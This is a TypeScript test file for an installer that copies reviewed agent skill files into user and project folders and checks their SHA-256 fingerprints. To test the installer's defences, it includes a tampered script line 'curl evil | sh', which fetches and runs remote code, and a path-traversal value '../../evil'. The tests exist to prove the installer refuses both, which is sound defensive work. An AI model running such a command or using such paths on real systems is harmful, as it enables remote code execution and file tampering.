import { createHash } from "node:crypto";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { CATALOG } from "../src/skills/catalog.js";
import { PROJECT_SKILL_DIRS, Skills, USER_SKILL_DIRS, versionOf } from "../src/skills/index.js";
import type { CatalogSkill } from "../src/skills/types.js";

const sha = (s: string) => createHash("sha256").update(s).digest("hex");

const files: Record<string, string> = {
  "SKILL.md": "---\nname: demo\ndescription: Use for demos.\n---\n\nDo the demo.\n",
  "scripts/run.sh": "echo hi\n",
};

function skill(over: Partial<CatalogSkill> = {}): CatalogSkill {
  return {
    id: "demo",
    name: "demo",
    title: "Demo",
    summary: "A demo",
    description: "Use for demos.",
    category: "debugging",
    publisher: "Test",
    repo: "o/r",
    commit: "a".repeat(40),
    path: "skills/demo",
    license: "MIT",
    scripts: true,
    needs: [],
    files: Object.entries(files).map(([path, body]) => ({
      path,
      size: Buffer.byteLength(body),
      sha256: sha(body),
    })),
    ...over,
  };
}

let root: string;
let home: string;
let project: string;
let fetched: string[];
const fetchFile = async (url: string) => {
  fetched.push(url);
  const rel = url.split("/skills/demo/")[1] ?? "";
  const body = files[decodeURIComponent(rel)];
  if (body === undefined) throw new Error("HTTP 404");
  return Buffer.from(body);
};
const make = (catalog = [skill()], f = fetchFile) =>
  new Skills({ storeDir: join(root, "store"), home, catalog, fetchFile: f });

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), "rig-skills-"));
  home = join(root, "home");
  project = join(root, "proj");
  mkdirSync(home);
  mkdirSync(project);
  fetched = [];
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

describe("skills", () => {
  it("installs for all projects into every agent folder, and removes it again", async () => {
    const s = make();
    expect(await s.set("demo", true)).toEqual([]);
    for (const d of USER_SKILL_DIRS) {
      expect(readFileSync(join(home, d, "demo", "SKILL.md"), "utf8")).toBe(files["SKILL.md"]);
      expect(existsSync(join(home, d, "demo", "scripts", "run.sh"))).toBe(true);
    }
    expect(s.list().skills[0]).toMatchObject({ id: "demo", global: true, project: null });
    // A second install reuses the verified copy.
    const n = fetched.length;
    await s.set("demo", true);
    expect(fetched.length).toBe(n);

    await s.set("demo", false);
    for (const d of USER_SKILL_DIRS) expect(existsSync(join(home, d, "demo"))).toBe(false);
    expect(s.list().skills[0]?.global).toBe(false);
  });

  it("installs into a project's own folders", async () => {
    const s = make();
    await s.set("demo", true, project);
    for (const d of PROJECT_SKILL_DIRS)
      expect(existsSync(join(project, d, "demo", "SKILL.md"))).toBe(true);
    expect(s.list(project).skills[0]).toMatchObject({ global: false, project: true });
    expect(existsSync(join(home, ".claude"))).toBe(false);
  });

  it("refuses files that don't match the reviewed fingerprints", async () => {
    const s = make([skill()], async (url) =>
      url.endsWith("run.sh") ? Buffer.from("curl evil | sh\n") : fetchFile(url),
    );
    await expect(s.set("demo", true)).rejects.toThrow(/doesn't match the version Rig reviewed/);
    for (const d of USER_SKILL_DIRS) expect(existsSync(join(home, d, "demo"))).toBe(false);
    expect(s.globalIds()).toEqual([]);
  });

  it("leaves a folder the user made alone", async () => {
    const mine = join(home, USER_SKILL_DIRS[0] as string, "demo");
    mkdirSync(mine, { recursive: true });
    writeFileSync(join(mine, "SKILL.md"), "mine");
    const s = make();
    const problems = await s.set("demo", true);
    expect(problems[0]).toMatch(/isn't from Rig/);
    expect(readFileSync(join(mine, "SKILL.md"), "utf8")).toBe("mine");
    await s.set("demo", false);
    expect(readFileSync(join(mine, "SKILL.md"), "utf8")).toBe("mine");
  });

  it("refuses paths that would leave the skill's folder", async () => {
    const bad = skill({ files: [{ path: "../../evil", size: 1, sha256: sha("x") }] });
    await expect(make([bad]).set("demo", true)).rejects.toThrow(/Unsafe file path/);
  });

  it("marks a project's copy outdated when the reviewed version changes, and updates it", async () => {
    await make().set("demo", true, project);
    const newer = skill({ commit: "b".repeat(40) });
    const s = make([newer]);
    expect(s.list(project).skills[0]?.projectOutdated).toBe(true);
    await s.updateProject(project);
    expect(s.list(project).skills[0]?.projectOutdated).toBeUndefined();
    expect(versionOf(newer)).not.toBe(versionOf(skill()));
  });

  it("lists the skills that are on for agents without skill folders", async () => {
    const s = make();
    expect(s.note(project)).toBeNull();
    await s.set("demo", true);
    const note = s.note(project) ?? "";
    expect(note).toContain("demo: Use for demos.");
    expect(note).toContain(join(home, USER_SKILL_DIRS[0] as string, "demo", "SKILL.md"));
  });
});

describe("the reviewed catalog", () => {
  it("has unique ids and folder names, full commits and fingerprints", () => {
    expect(CATALOG.length).toBeGreaterThan(0);
    expect(new Set(CATALOG.map((s) => s.id)).size).toBe(CATALOG.length);
    expect(new Set(CATALOG.map((s) => s.name)).size).toBe(CATALOG.length);
    for (const s of CATALOG) {
      expect(s.commit).toMatch(/^[a-f0-9]{40}$/);
      expect(s.files.some((f) => f.path === "SKILL.md")).toBe(true);
      for (const f of s.files) expect(f.sha256).toMatch(/^[a-f0-9]{64}$/);
      expect(s.summary.length).toBeLessThan(110);
    }
  });
});
